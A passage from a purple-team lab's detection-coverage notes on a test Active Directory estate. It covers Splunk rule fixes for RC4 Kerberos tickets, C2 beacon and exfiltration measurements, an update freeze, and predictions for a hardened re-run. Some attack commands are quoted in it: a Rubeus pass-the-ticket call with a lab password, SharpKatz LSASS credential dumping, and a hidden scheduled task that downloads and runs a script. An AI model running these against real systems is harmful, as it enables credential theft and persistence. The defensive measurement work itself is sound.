checking RC4 coverage from this cell would conclude the estate has it instrumented.

**The owed work changes accordingly.** This is no longer a rule awaiting a positive test after
enforcement; it is a rule that needs `4768` as well as `4769` before that test means anything.

> **Applied, 9 Nov 2026 - and this is the one fix that does not wait for step 8.** The rule now
> reads `(EventCode=4768 OR EventCode=4769)` and splits the output by message type, because a
> `0x17` TGS is a downgraded Kerberoast while a `0x17` TGT is an account still holding and using
> an RC4 key - different findings from the same encryption type.
>
> It is exempt from the no-changes-between-columns discipline **because it is bundle 4's
> prerequisite**, and the exemption is narrow: without it, AES enforcement produces
> `✗ silent → ✗ silent`, and that silence would mean *"the rule is pointed at the wrong event"*
> rather than *"enforcement worked"*. Fixing it afterwards cannot recover the measurement.
>
> The before column is unaffected - `#13`'s cell was measured as silent against a control showing
> zero `0x17` in `4769`, which the fix does not change. What changes is that the after column can
> now say something. The post-enforcement test still has to use a **TGT**, since that is where
> this estate produces RC4; testing with a TGS would pass against a rule that still could not see
> the real case.
>
> `enableSched` stays `0`. Pre-enforcement the rule returns this estate's legitimate RC4, which
> is not an alertable condition; scheduling belongs with the bundle that makes `0x17` anomalous.

> **Deployed and verified on the live instance, 10 Nov 2026.** The repository commit was not the
> deploy. Three things had to be true, and only the third is evidence:
>
> 1. The stanza on disk parses. `btool savedsearches list --debug` attributed the five-line
>    `search` to `purple_lab/default/savedsearches.conf` with every continuation intact.
> 2. `splunkd` serves it. It did not, at first - `btool` reads the file, `| rest` reads memory, and
>    for several minutes they disagreed: `ima_4768` returned `ne` while the file was already
>    correct. A `savedsearch/_reload` against the app's namespace fixed it, after which `| rest`
>    returned `da`.
> 3. The rule returns the events it was blind to. It does:
>
> | `Account_Name` | `Service_Name` | Message type | Count | Source |
> | -------------- | -------------- | ------------ | ----- | ------ |
> | `SQLService` | `krbtgt` | TGT (AS-REP) | 1 | `192.168.182.138` |
> | `fcastle` | `krbtgt` | TGT (AS-REP) | 1 | `192.168.182.133` |
>
> **Both are `4768`. Neither is `4769`.** The cell above inferred this from a control count; the
> post-fix rule now produces it directly. The old rule was not under-scoped on these two tickets,
> it was structurally incapable of returning either one at any threshold - and `fcastle`'s came
> from `.133`, the attacker's own host.
>
> One divergence recorded rather than left silent: the instance kept the original one-line
> `description`, while the repository carries the longer text explaining the two message types.
> Behaviourally irrelevant, every other field identical, but it is drift of exactly the kind
> [CASE-07](investigations/CASE-07-the-loudest-rule-is-not-in-the-repo.md) is about, so it is
> written down here instead of being discovered later.

**A method correction this deploy forces.** Every "the fix is applied" claim in this matrix so far
has rested on the repository diff. That is not sufficient: for an interval of this deploy the file
was right, `btool` agreed it was right, and the running rule still read only `4769`. Had AES
enforcement been switched on in that window, `#13` would have measured
`✗ silent → ✗ silent` for precisely the reason the fix existed to remove, and the matrix would have
recorded "enforcement worked" over a rule that never changed. **A config edit is not a rule change
until `| rest` says so.** Fixes held for step 8 are owed this three-step check, not a diff.

**Why the before column could not have caught this on its own.** Pre-hardening, the rule is
expected to be silent, so a silent result looks like confirmation. It took measuring a *different*
phase - Pass-the-Ticket, which has no rule and therefore no cell - to find out that RC4 was
present the whole time. A matrix built only from rules that exist cannot find the gaps between
them.

### #14 - Sliver C2 Beacon by JA4, phase 5a: ✓ fires on one of two hosts

Measured on 6 November, written up in the same section. The shipped fingerprint matches the one
the run produced exactly, with no drift from v3:

| Host | Handshakes | Window | Mean interval | Jitter | Rule |
| ---- | ---------- | ------ | ------------- | ------ | ---- |
| SPIDERMAN (`.138`) | 11 | 12:04:15-12:09:15 | 30.0 s | 23.9 s | fires |
| THEPUNISHER (`.137`) | 1 | - | n/a | n/a | silent |

The fingerprint is present on both endpoints and the alert covers one, because `where count > 5`
needs more than a single handshake to call something a beacon. The cell is recorded as `✓ fires`
with that asymmetry named, since reading the alert alone loses half the evidence.

> **Corrected 26 December 2026.** Both numbers in the SPIDERMAN row come from reading two processes as one.
> Each reconnected every 60.0 s with less than 0.2 s of spread, for five minutes, until its session held.
> THEPUNISHER's one handshake opened a session of 9.2 hours that this rule
> [could not see](#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session).

---

### #15 - Large Outbound Transfer, phases 11 and 12: ✓ fires on both exfils, plus one false positive

`enableSched = 0`, so measured by running the search. Three rows:

| `_time` | orig_h | MB out | ports | verdict |
| ------- | ------ | ------ | ----- | ------- |
| 6 Nov 17:20 | `192.168.182.137` | 14.3 | 80, 138, 443, **8080** | IPv4 exfil |
| 6 Nov 17:30 | `fd15:...:336d:c973` | 66.8 | 136, 443, **8080**, 8081 | IPv6 exfil |
| 6 Nov 16:40 | `192.168.182.137` | 12.5 | 80, 137, 138, 443 | ~~**false positive**~~ see the correction of 28 December below |

Both exfiltration phases fire, including the IPv6 one - the rule's IPv6 branch works against a
real transfer, which is the first time it has been exercised.

**The third row, attributed.** The `values(resp_p)` list in the rule's output names which ports
appeared and says nothing about how the bytes divide, so the row had to be broken down before it
could be called anything:

```
... | where orig_h="192.168.182.137" AND _time>=...16:40 AND _time<...16:50
| stats sum(orig_bytes) as bytes by resp_h resp_p service | sort -bytes
```

| resp_h | port | service | bytes |
| ------ | ---- | ------- | ----- |
| `20.209.97.107` | 443 | ssl | **13,091,342** |
| `192.168.182.131` | 9997 | - | 2,573,830 |
| `4.208.165.242` | 443 | ssl | 24,278 |
| `192.168.182.255` | 137 | dns | 150 |

One destination accounts for all of it: 12.5 MB of ordinary Microsoft HTTPS. A hypothesis that
NetBIOS broadcast was inflating the total was wrong by four orders of magnitude - port 137
contributed 150 bytes. And the forwarder exclusion works: 2.57 MB to `.131:9997` is in the raw
data and absent from the rule's 12.48 MB sum.

So this is the placeholder threshold doing exactly what its own description predicts: 10 MB per
10 minutes was never calibrated and a single Windows service download clears it.

> **Corrected 28 December 2026.** Neither ordinary nor a download. These bytes went out, and they are
> [Defender sending the implant it had just met to Microsoft](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft): event `2050` names
> `C:\Temp\GlobalProtect_Update.exe` at 16:48:28, eleven seconds after the second flow began.

**This row is also where the verbatim-search rule earned itself.** An independent measurement of
the same window, taken from the same Splunk instance, read this traffic as *below* threshold and
recorded it as background. It used a per-flow filter - `orig_bytes > 1000000`, then a table of
individual connections - and by that reading it is correct: the two flows are 8,409,958 and
4,205,343 bytes, and neither reaches 10 MB on its own. But the shipped rule does
`bucket _time span=10m | stats sum(orig_bytes)` before it compares, and 8.4 + 4.2 = 12.6 MB in
one bucket. The rule fires. The difference between the two readings is not the data - both runs
saw the same bytes - it is that one applied the rule's aggregation and the other did not.

That is worth more than the cell. A per-flow view of a volume rule inverts its verdict whenever
an attacker, or Windows Update, splits a transfer; it is the same class of mistake as judging a
threshold rule by eye. The exfil rows survive either reading because each is a single large PUT,
which is precisely why the error would not have been caught on the true positives.

**Which makes it the third instance of one pattern, and that pattern is the finding.** This false
positive could not have appeared in the benign baseline, because the guests had no working egress
during that window (the dated 6 November note in [the v4 README](README.md) has the measurements) - so the baseline measured `Large Outbound` against telemetry traffic only and found four rows,
all of them monitoring. Alongside `#10` (a benign LSASS reader that needs a Sysmon restart the
window contained none of) and `#2` (a fourth OneDrive binary that did not run in the window), that
is three rules whose false-positive profile the benign window was structurally unable to measure.
Three independent cases, one cause: **a false positive the baseline cannot see is a false positive
whose trigger the baseline's conditions excluded.** For `#15` the excluded condition is the thing
step 8 exists to fix, which means its threshold cannot be calibrated until that is done - the
rule and the fix are waiting on the same event. (28 December 2026: two cases, not three. The `#15` row was not a
false positive, as corrected above. `#10` and `#2` stand.)

---

## What four bundles revealed about v4's own premise

v4 was built to measure an **un-hardened** estate, harden it, and re-measure. Four bundles in, that
premise is partly false, and the measurement is what found it:

| Bundle | Planned content | Actually missing |
| ------ | --------------- | ---------------- |
| 1 - Audit policy | advanced audit subcategories, SACLs | **one** subcategory (`Directory Service Access`) |
| 2 - Credential protection | six controls | **three** |
| 4 - Account and Kerberos | AES-only, lockout, 14-char, quota, LAPS, gMSA | lockout and password policy were in force since June; AES-only needed a lever none of the three documented ones provided |
| 5a - PowerShell logging | script-block, module, transcription | **transcription only**, and that is a step-8 item |

**Three of the four were substantially already applied.** The "before" column was not measuring an
un-hardened domain; it was measuring a partly-hardened one whose hardening nobody had inventoried.

That changes what the before/after frame is worth, and not downwards. A matrix that compared a
truly bare estate to a hardened one would mostly restate vendor documentation. This one keeps
finding that **the configuration and the belief about the configuration had drifted apart** - and
every instance was found by measuring rather than by reading a plan: `SQLService` already at AES256
while the register called it the RC4 exception, PowerShell logging already complete while the plan
budgeted a bundle for it, AppLocker applying an empty policy on a schedule.

The honest statement of what v4 measures is therefore not "hardening improves detection". It is
**"what an estate actually runs, versus what its own documentation says it runs"** - which is the
more useful question and the one this lab turned out to be able to answer.

## Windows Update frozen, 11 Nov 2026 - declared, with its cost

All three hosts installed updates on 10 November, between the bundles and the re-run. **An update
mid-measurement changes binaries, Defender definitions and sometimes firewall rules**, so a
before/after comparison that straddles one is comparing two estates rather than two configurations.
It is frozen from here to the end of step 8.

### The service cannot be held disabled on Windows 10, and the Server can

`wuauserv`, `UsoSvc` and `WaaSMedicSvc` were set to `Start = 4` through the registry rather than
`Set-Service`, because `WaaSMedicSvc` is protected and is the component that re-enables the others.

| Host | After first reboot |
| ---- | ------------------ |
| HYDRA-DC (Server 2022) | all three **`Disabled` / `Stopped`** - held |
| THEPUNISHER (Win10 22H2) | `wuauserv` back to **`Manual` / `Running`** |
| SPIDERMAN (Win10 22H2) | `wuauserv` back to **`Manual` / `Running`** |

Disabling the scheduled tasks under `\Microsoft\Windows\UpdateOrchestrator\` and
`\Microsoft\Windows\WindowsUpdate\` disabled 6 of 16 on each workstation - Windows protects the
other 10 - and after a **second** reboot `wuauserv` was `Manual` / `Running` again on both.

**This is the seventh appearance of the session's pattern, with a new variant.** The others refused
the change (`Set-Service`, `Get-NetFirewallRule`) or accepted it and stored nothing
(`Add-MpPreference`). This one **accepts it, persists it, and then silently undoes it at boot** - the
registry read back `4` every time, right up to the restart. Only a reboot could tell the difference,
which is why the check was run twice: the first reboot is what reverts it, so one reboot proves
nothing.

### The lever that works is the policy, not the service

| Setting | Value | Effect |
| ------- | ----- | ------ |
| `NoAutoUpdate` | `1` | never check automatically |
| `AUOptions` | `1` | never download, never install |
| `DoNotConnectToWindowsUpdateInternetLocations` | `1` | no Microsoft update endpoints |
| `WUServer` / `WUStatusServer` | `http://127.0.0.1:8530` | points the client at a WSUS that does not exist |
| `UseWUServer` | `1` | makes the redirect binding |

The service may run; it has nowhere to go. Verified on both workstations; the DC needs none of it.

**Baseline marker, so the freeze is testable rather than asserted:**

| Host | Build | UBR |
| ---- | ----- | --- |
| THEPUNISHER | `10.0.19045` | **6456** |
| SPIDERMAN | `10.0.19045` | **6456** |
| HYDRA-DC | `10.0.20348` | **169** |

`Get-HotFix` is not the instrument - it returns 10 entries and does not carry Windows 10 quality
updates - so `UBR` is the number to re-read. If none has moved by the end of step 8, the freeze
held. The DC's three services were re-checked after its reboot and are still `Disabled` /
`Stopped`, so the Server/Windows 10 split is confirmed on a second reading rather than inferred
from one.

> **Read again on 23 December: no cumulative update was installed, but the policy had been off since 4
> December.** `UBR` is still 6456, 6456 and 169, and no host has an update waiting for a reboot. That is
> the reading this section owed, and it covers steps 7 and 8. It does not cover what updates by a path
> of its own, such as Edge or Defender. The freeze held with less than is declared here. At about 23:55
> (UTC+1) on 4 December `NoAutoUpdate` and `AUOptions` were removed on all three hosts, to let update
> traffic into [the step 8 window](#step-8-benign-window-with-internet---rule-15-measured-4-dec-2026),
> and nothing put them back: a change made for one window had no step that undid it. Step 7 had ended by
> then.
>
> | Host | Found on 23 December | After the repair |
> | ---- | -------------------- | ---------------- |
> | THEPUNISHER, SPIDERMAN | `NoAutoUpdate` and `AUOptions` empty, the redirect still in place | both back at `1`, redirect in place |
> | HYDRA-DC | `NoAutoUpdate` and `AUOptions` empty, never a redirect, `wuauserv` and `WaaSMedicSvc` at `3`, `UsoSvc` at `4` | both back at `1`, all three services at `4` |
>
> So the Server did not hold all three services either. A command given for the same window set
> `wuauserv` to Manual, which explains that one. What moved `WaaSMedicSvc` is not known. The repair was
> read back at once and not after a reboot, and only a reboot shows whether it holds, so
> [the pre-flight of step 9](README.md#build-sequence) reads it again. The freeze now runs to the end of
> step 9.

> **Added 28 December 2026: the number was watched for a change, and nobody asked what it says.** `20348.169` is older
> than [January 2022's `20348.469`](https://support.microsoft.com/kb/5009555), so the DC has no cumulative update from
> 2022 or later, and whatever it installed on 10 November was not one. The workstations are at [October
> 2025](https://support.microsoft.com/en-us/help/5066791), the month in which support for Windows 10 ended. The freeze itself
> was last read on 25 December, and nothing since has lifted it. Both are [in the risk
> register](risk-register.md#left-open-on-28-december).

### The cost, declared rather than discovered later

**Defender signature updates travel partly over the same channel.** Defender has been the most
effective control in this estate - it quarantined the Sliver implant on 22 October and again on 6
November, under two different threat names - and its behaviour in the step 7 re-run may differ from
November's because its definitions are now pinned. That is a real confound on the one cell the
hardening did not create, and it is written here so that a different Defender result in step 7 is
read as *possibly frozen signatures* rather than as a finding about the hardening.

> **Corrected 23 December.** The definitions were never pinned. Defender writes their version into its
> own log, and by that log they changed **13 times** after the freeze, each time within about twenty
> minutes of a boot or a resume. The version, and when it was first seen (UTC+1):
>
> | Host | On 11 Nov, at the freeze | Since |
> | ---- | ------------------------ | ----- |
> | HYDRA-DC | `1.463.217.0` | `1.463.246.0` 11 Nov 20:40, `1.463.274.0` 13 Nov 02:48, `1.463.586.0` 3 Dec 16:04, `1.463.606.0` 4 Dec 21:45, `1.463.622.0` 5 Dec 21:38, `1.467.10.0` 15 Dec 16:06, `1.467.123.0` 22 Dec 16:57 |
> | THEPUNISHER | `1.463.226.0` | **`1.463.599.0` 4 Dec 12:34**, `1.467.10.0` 15 Dec 16:00, `1.467.123.0` 22 Dec 16:54 |
> | SPIDERMAN | `1.463.226.0` | **`1.463.601.0` 4 Dec 16:04**, `1.467.9.0` 15 Dec 14:39, `1.467.123.0` 22 Dec 17:11 |
>
> **So step 7 ran on two sets of definitions.** Phases 1 to 5, in the night of 4 December, ran on
> `1.463.226.0` on both workstations. Phases 6 to 12 ran from 13:04 that day, with THEPUNISHER already
> on `1.463.599.0`. SPIDERMAN moved to `1.463.601.0` at 16:04, in the middle of phase 8. The confound
> declared here is real and points the other way: a different Defender result in those phases may come
> from newer definitions, not from frozen ones. The before-run had `1.463.84.0` on both.
>
> The command of 4 December also set Defender's `SignatureUpdateInterval` to `0`, on all three hosts. It
> did not hold them either: seven of the thirteen changes came after it. Nothing on these hosts pins the
> definitions, so the next run has to record the version and not assume it. The query:
>
> ```spl
> index=* source="WinEventLog:Microsoft-Windows-Windows Defender/Operational" earliest="11/10/2026:00:00:00"
> | rex field=_raw "(?i)(?:security intelligence|signature) version:\s*(?:AV:\s*)?(?<version>1\.\d+\.\d+\.\d+)"
> | where isnotnull(version)
> | stats count, min(_time) AS first, max(_time) AS last BY host version
> | eval first=strftime(first,"%m-%d %H:%M"), last=strftime(last,"%m-%d %H:%M")
> | sort host first
> ```

**Revert** is deleting `WUServer`, `WUStatusServer` and `UseWUServer`, and setting `NoAutoUpdate` to
`0`.

## Attacker toolchain pinned, 11 Nov 2026 - and the gap it exposes in the before column

Kali was updated the same day, for the same reason the Windows hosts' updates were frozen: the
estate had drifted and the drift needed to stop before the re-run. The update broke partway -
`dpkg-deb: <decompress> subprocess failed`, a corrupt `texlive` archive - and left `apt` with
unsatisfied dependencies, which is a worse state to measure from than either the old or the new one.
Clearing the cache and removing `texlive*` and `tipa` restored consistency.

**It is deliberately left unfinished at 205 packages pending.** `apt` is consistent, every tool runs,
and completing the upgrade would change more variables immediately before the measurement. The same
reasoning as the Windows freeze: stability beats currency inside a measurement window.

| Package | Version |
| ------- | ------- |
| `python3-impacket` | **0.13.1-1** |
| `impacket-scripts` | 1.10 |
| `hashcat` | **7.1.2+ds1-4** |
| `netexec` | 1.5.1-0kali2 |
| `crackmapexec` | 5.4.0-0kali7 |
| `responder` | 3.2.2.0-0kali2 |
| `bloodhound` | 9.8.0~rc3-0kali1 |
| `sharphound` | 2.17.1-0kali1 |
| `azurehound` | 3.1.2-0kali1 |
| kernel | 7.2.15+kali-amd64 |

Verified running, not merely installed: `GetUserSPNs.py` prints `Impacket v0.13.1`, `hashcat`
prints `v7.1.2`, and `~/kerbrute/` still holds `users.txt`, `users_clean.txt` and `spray.sh` - the
inputs the 6 November run used.

### The gap this exposes, which is the more useful half

**The 6 November run has no toolchain record.** Nobody wrote down which `impacket` produced the
before column, and it cannot be recovered now.

That matters for one cell specifically. The Kerberoast prediction turns on **which etype `impacket`
requests by default** - `#3` keys on RC4 and this estate's roast came back AES because
`GetUserSPNs` asked for no particular etype. That default has changed between impacket releases.
So if phase 4a moves in step 7, the candidate causes are:

1. the hardening (AES-only at the fourth lever),
2. Defender's pinned signatures,
3. **a different `impacket` default than the before run used** - and this one cannot be ruled out,
   because the before run's version was never recorded.

**Addendum, 11 Nov 2026 - v3's own captures close candidate 3 for this target.** Archived
screenshots from the v3 run (20 Oct, impacket **v0.14.0.dev0**) show `GetUserSPNs` against
`SQLService` returning **`$krb5tgs$18$`** - etype 18, AES256 - on the *un-hardened* domain with RC4
still permitted. A TGS is encrypted with the service account's own key, and `SQLService` holds
`msDS-SupportedEncryptionTypes = 16` (AES256 only, measured 10 Nov), so the KDC has no RC4 key to
issue for it whatever the tool requests or the domain default allows. **So `#3` is structurally
silent for `SQLService` across every version of this experiment** - v3, the before column and step
7 alike - and the impacket-version candidate is moot for that one cell. It would matter only against
an SPN account that holds an RC4 key, and this estate has none. (The version also moved the wrong
way for a forward comparison: v3 ran `0.14.0.dev0`, the pin is `0.13.1` - the apt repair replaced a
dev build with the packaged release.)

**Three named candidate causes is still better than an argument**, and two of the three are now
pinned and written down. The third is a permanent limitation on one cell, and it belongs in the
matrix rather than in a conversation about the matrix later.

> **Corrected 23 December.** Candidate 2 was written down and was not pinned: the definitions moved 13
> times after the freeze. See [the history](#the-cost-declared-rather-than-discovered-later).

**Generalised, because it is the cheapest lesson here:** a before/after comparison has to version
the *instruments* as well as the subject. This project pinned the estate carefully and never
thought to pin the attacker, which is half the experiment.

## Before-run execution record (6 Nov) - the parity baseline for step 7

Reconstructed from the session transcript (which spans 22 Oct onward and mixes the v3 run, the
6 Nov before-run and step-7 prep). This is a **measurement map**, not an attack playbook: phase,
account, the event the matrix independently recorded, and where the command itself lives. It is
cross-checked against the matrix's own timestamps; the matches are the proof it is the right run.

| Phase | Account | Measured event (independently recorded elsewhere in this matrix) | Command lives in |
| ----- | ------- | ---------------------------------------------------------------- | ---------------- |
| 1 recon | unauth | `userenum` ~11:03; `#11` silent (structural) | playbook PHASE 1.5, `/tmp/users60.txt` |
| 2 spray | → `fcastle` recovered 11:32:01 | spray 11:32:00.913-01.425 | playbook PHASE 2, password `Password1` |
| 2c lockout | `tstark` | `4740` lockout 11:32:05-06 | `kerbrute bruteuser tstark` |
| 4a roast | `fcastle` | `4769` SQLService `0x12` **11:48:12.513**, and `fcastle` `4768` `0x17` **11:48:12.502** - the 11 ms gap this matrix already flags | playbook PHASE 4 |
| 5 C2 | - | JA4 beacon on SPIDERMAN `.138` | implant ~~`MicrosoftEdgeUpdate.exe` (built `STEADY_HEIGHT.exe`)~~ `C:\Temp\GlobalProtect_Update.exe` ([corrected 28 December 2026](#phase-5---sliver-c2-implant-2--fires--14-fingerprint-holds-threshold-slipped-by-the-session)) |
| 6 PtT | `SQLService` | `4768` `0x17` **12:21:45.874** from `.138` | v3 Rubeus `asktgt ... /ptt` |
| 7 WinRM | SQLService ticket | Zeek `.138`→`.137`:5985 | v3 `Invoke-Command -Authentication Kerberos` |
| 8 LSASS | - | `#10` EID 10 | SharpKatz, v3 materials - **not in transcript; user-run** |

**The chain is `fcastle` → `SQLService` → RC4 Pass-the-Ticket → WinRM → LSASS.** Step 7 reproduces
this, not v3's `pparker` chain. The lab credentials are documented in `v2/01_lab_setup.md` and the
command strings in the playbook and the v3 captures the phase register maps; they are not
re-transcribed here.

**Phase 8 is the one gap in the record:** the SharpKatz command and its timestamp are not in the
transcript - that phase was run by the user from v3 materials. For step 7 the command comes from the
v3 captures (SharpKatz `--Command logonpasswords`), and it must run on **both** hosts per the run
plan.

## Phase register - what this matrix's phase numbers actually point at

Built 11 Nov 2026, before writing the step 7 hand-over, because **this mapping existed nowhere.**
The matrix labels cells `2a`, `4a`, `5b`, `9c`; `v2/02_attack_playbook.md` has eight phases
numbered differently; `v3/README.md` names phases in prose with no numbers at all. Three schemes,
no key.

It has already cost one error in this project: an instruction in this session pointed an operator
at *"phase 6 in the playbook"* for Pass-the-Ticket. Playbook phase 6 is credential dumping. **Had it
been run, the wrong phase would have executed and the wrong cell been measured, and nothing in the
output would have said so.**

| Matrix phase | What it is | Where the commands are |
| ------------ | ---------- | ---------------------- |
| **1** | `kerbrute userenum` | `v2` **PHASE 1**, step 1.5 |
| **2 / 2a / 2c** | password spray, and the lockout it provokes | `v2` **PHASE 2** |
| **3** | LOLBin execution | `v2` **PHASE 3** - **never executed, N/E in both columns** |
| **4a** | Kerberoasting | `v2` **PHASE 4** |
| **5a / 5b** | Sliver implant and C2 beacon | `v2` **PHASE 5** |
| **6** | Pass-the-Ticket | **no playbook entry** - `v3/README.md` prose only: `Rubeus asktgt /user:SQLService` on SPIDERMAN with the cracked credential |
| **7** | WinRM lateral movement | **no playbook entry** - `v3` prose only: SPIDERMAN → THEPUNISHER, port 5985 |
| **8** | LSASS access | `v2` **PHASE 6**, the dump half |
| **9b** | SAM hive via `reg save` | `v2` **PHASE 6**, step 6.2 - ~~**N/E in v4**~~ N/E in the before-run, run in step 7 and step 9 (28 Dec 2026) |
| **9c** | DCSync | `v2` **PHASE 6**, step 6.4 - **N/E in v4; it also failed in v2** |
| **10** | scheduled-task persistence | `v2` **PHASE 7** |
| **11, 12** | exfiltration, two transfers | `v2` **PHASE 8** |

### Two phases have no written commands anywhere

**Phases 6 and 7 - Pass-the-Ticket and WinRM lateral movement - exist only as v3 prose.** They are
not in the playbook. Phase 6 is the cell where both bundle 4a and bundle 4b were predicted to act,
and phase 7 is the lane the firewall work deliberately kept open. **The two phases carrying the
sharpest predictions in step 7 are the two with no reproducible procedure**, which means their
re-run depends on an operator reconstructing them from a paragraph.

That is recorded as a gap in the project, not as a note about the hand-over.

**Partly closed, 11 Nov 2026 - v3's screenshots recover the Pass-the-Ticket procedure.** Archived
captures from the v3 run (20 Oct) document phase 6 exactly: over a Sliver session on SPIDERMAN,
`execute-assembly Rubeus.exe asktgt /user:SQLService /password:MYpassword123# /domain:MARVEL.LOCAL
/dc:192.168.182.135 /ptt` (Rubeus v1.6.4). It is reproducible now, and further v3 captures (below) recover phase 7 as well, so neither phase
is reconstruction-from-prose any longer.

**And they fix the un-hardened baseline this phase's step-7 prediction is measured against.** In v3,
Rubeus derived an `rc4_hmac` hash and the request **succeeded** - "TGT request successful", and the
imported ticket carried `KeyType: rc4_hmac`. That is the `4768` `0x17` RC4 TGT the matrix discusses,
captured at source. The step-7 prediction is that after lever 4 this exact call **fails**: Rubeus
asks specifically for a Kerberos TGT with an RC4 key and has no NTLM path to fall back to, unlike
the interactive logon in the Nov 10 `rc4test` probe. The before-behaviour is now evidence rather
than inference, so a failure in step 7 is a clean measurement of lever 4.

**And a further set of v3 captures recovers phases 7, 8 and 10, with two before/after baselines that
matter.**

- **Phase 7 - WinRM lateral.** From SPIDERMAN: `Invoke-Command -ComputerName THEPUNISHER
  -Authentication Kerberos -AsJob -ScriptBlock { ... }`, which produced a second Sliver session on
  THEPUNISHER (`frankcastle`). Bundle 3b **deliberately left WinRM open east-west**, so step 7
  should still succeed and still raise no Splunk alert (Sigma-only coverage). This is the lane the
  firewall work kept open on purpose; a *failure* here would be a regression, not a win.
- **Phase 8 - LSASS, and the cleanest bundle-2 before/after in the project.** In v3,
  `execute-assembly SharpKatz.exe --Command logonpasswords` **on THEPUNISHER** recovered
  the domain administrator's credential from CredMan, in clear (the value is in `v2/01_lab_setup.md`;
  it is not repeated in this analysis doc). THEPUNISHER now carries `RunAsPPL`
  (bundle 2), so step 7's SharpKatz should return **nothing** - SharpKatz reads LSASS cross-process
  and the implant is not a PPL. Note this is a different access pattern from the Task Manager dump
  tested in bundle 2 (in-process .NET assembly vs a GUI dump), but both cross the same PPL boundary,
  so the prediction holds and the cell gets two independent attack paths against one control.
- **Phase 10 - persistence.** `Register-ScheduledTask -TaskName "Updater" -Action (powershell
  -WindowStyle Hidden -c IEX(DownloadString update.ps1)) -Trigger AtLogOn -Principal (SYSTEM,
  RunLevel Highest)`. It should still fire `#9` on `4698`; nothing in five bundles touches
  scheduled-task creation.

**A Defender-timing nuance that bears on the signature freeze.** On 20 Oct the implant **ran** -
the Sliver session established and Windows Security showed "No current threats" - and Defender's
`ExclusionPath`/`ExclusionProcess`/`ExclusionExtension` were all empty, so the bypass was genuine,
not a misconfigured exclusion. Defender quarantined the same-named binary only on 22 Oct, after a
signature update. So this implant's detection depends on a definition that post-dates its first run,
and the freeze pins definitions at the current (up-to-date) state - step 7 should therefore catch
it, but the dependency is why the freeze was recorded as a confound rather than ignored.

> **Corrected 23 December.** The freeze did not pin the definitions, and they moved during step 7
> itself. See [the history](#the-cost-declared-rather-than-discovered-later).


### One thing the register surfaced on the way past

`v2`'s own phase 6 write-up already states: *"Defender real-time scan flagged `reg save HKLM\SAM`
on behaviour (**EC1116/1117**), not just signature"*, and that **AMSI blocked the Mimikatz DCSync
call in memory** - *"the control that actually worked against DCSync"*.

So Defender detection events were documented in this repository in v2, while the v4 Defender
section asserted that none existed in the index. The claim was
[corrected on 10 November](#defender-the-fifth-layer-nobody-counted---measured-9-nov-2026) from
`_indextime` evidence; this is a second, independent corroboration that was sitting in the
repository the whole time.

**And AMSI is a ~~seventh~~ sixth layer with no cell**, named in the lab's own playbook as the only thing
that stopped DCSync. The matrix counts Splunk, Wazuh, Suricata, Zeek, and now Defender. It does not
count AMSI, and the phase it blocked is marked N/E - so the one control with a confirmed block in
this estate's history appears nowhere in its coverage measurement.

## Step 7 - the full re-run, predicted before it happens

Written on 11 Nov 2026, before the chain is run against the hardened estate. The point of writing
it now is that a prediction recorded afterwards is a description.

**Measurement method is unchanged and does not require enabling anything.** Every cell in this
project is measured by re-running the rule's SPL over the run's window, not by reading alert
history - that is how the benign baseline was measured and how the before column was. So the three
rules added on 10 November stay `enableSched = 0` and their cells are still measurable. The
no-changes-between-columns discipline holds.

### What each phase meets now that it did not before

| Phase | Control it now meets | Prediction | Confidence |
| ----- | -------------------- | ---------- | ---------- |
| 1 - enumeration | none | **unchanged**: structural gap, four layers hold evidence, nothing alerts | high - nothing in five bundles targets it |
| 2a - password spray | none new; the FGPP predates v4 | **unchanged**: `60205` fires, the spray rule does not | high |
| 2c - lockout | none | **unchanged** | high |
| 4a - Kerberoast | AES-only at lever 4 | **split**: a default-etype roast still succeeds and `#10` still catches it; an *explicit RC4 downgrade* is now refused by the KDC | medium - the roast's etype choice is the tool's, not ours |
| 5a/5b - C2 implant | **Defender, now forwarded from all three hosts** | **the implant may not survive at all.** Defender quarantined it on 22 Oct (`Trojan:Win32/Sabsik.EN.A!ml`) and on 6 Nov (`Trojan:Win32/Gracing.I`) - both times unseen by the SIEM. It is now visible. | **high that Defender acts, unknown whether the operator works around it** |
| 6 - Pass-the-Ticket | AES-only at lever 4, **plus** Protected Users | **should fail twice over**: `Rubeus asktgt` with an RC4 key has nothing to negotiate, and `SQLService` is in Protected Users so its NTLM fallback is refused too | medium-high - predicted, never measured |
| 7 - lateral WinRM | deliberately untouched | **unchanged and still unalerted** - the lane the plan kept open on purpose | high |
| 8 - LSASS dump | `RunAsPPL` on THEPUNISHER only | **asymmetric by design**: fails on THEPUNISHER, succeeds on SPIDERMAN, and Defender catches it on both - now visibly | high, measured three times already |
| 11/12 - exfil to `\\SPIDERMAN` | SMB closed in **both** address families | **the transfer cannot start.** Zeek records refused SYNs as `S0`; `Large Outbound Transfer` has nothing to return | high - measured directly on 10 Nov |

### The three predictions most worth being wrong about

**Defender may end the run early.** It has stopped this implant twice, three weeks apart, under two
different threat names. If it does so again the chain never reaches the later phases - a legitimate
result, and one that would leave several cells unmeasured rather than measured-as-silent. **Those
two outcomes must not be collapsed**, which is what the `M` and `→` marks exist for.

**Phase 6 is the only cell where prevention and detection were predicted to move together**, and
both predictions are untested. If Pass-the-Ticket fails, `#13` stays silent - and that silence will
mean *prevented*, not *missed*. The matrix now has three categories for that
(evidence erased, evidence written with no rule, rule fires) and this cell is the test of whether
they are distinguishable in practice.

**The NTLM fallback path is the one new thing to watch everywhere.** Bundle 4a showed that blocking
RC4 Kerberos pushes authentication onto NTLM, and nothing in the pack reads `4776` yet - the rule
exists but is unscheduled. Running its SPL over the run's window is the first real test of whether
it catches an attacker doing what the hardening pushed them into.

### Operational run plan - the order, the measurement, and the five things easy to miss

Written 11 Nov 2026, before the run. The attack commands come from the lab's own materials
(`v2/02_attack_playbook.md` and the v3 captures the phase register maps); this plan does not
re-author them. What is fixed here is the **order**, the **measurement per phase**, and the
**global rules** that keep the column comparable.

**Global rules, applied to every phase:**

1. **Capture the attack START timestamp** for each phase. Every measurement window is bounded from
   it and widened by **+1 h** for the HYDRA-DC clock skew this matrix documents. Correlate on
   content, never on exact host time.
   **Corrected 22 December:** the hour is HYDRA-DC's time zone, `FLE Standard Time` against the
   workstations' `Central Europe Standard Time`, not a skew, as
   [the 15 December note](#the-instrument-that-works-is-on-the-sensor-not-the-host) records. A real
   lag does exist, in the hosts' firewall logs: the sum of the clock corrections since the last boot. A
   reboot before the run clears it, but it builds up again. On 22 December it was tens of seconds on the
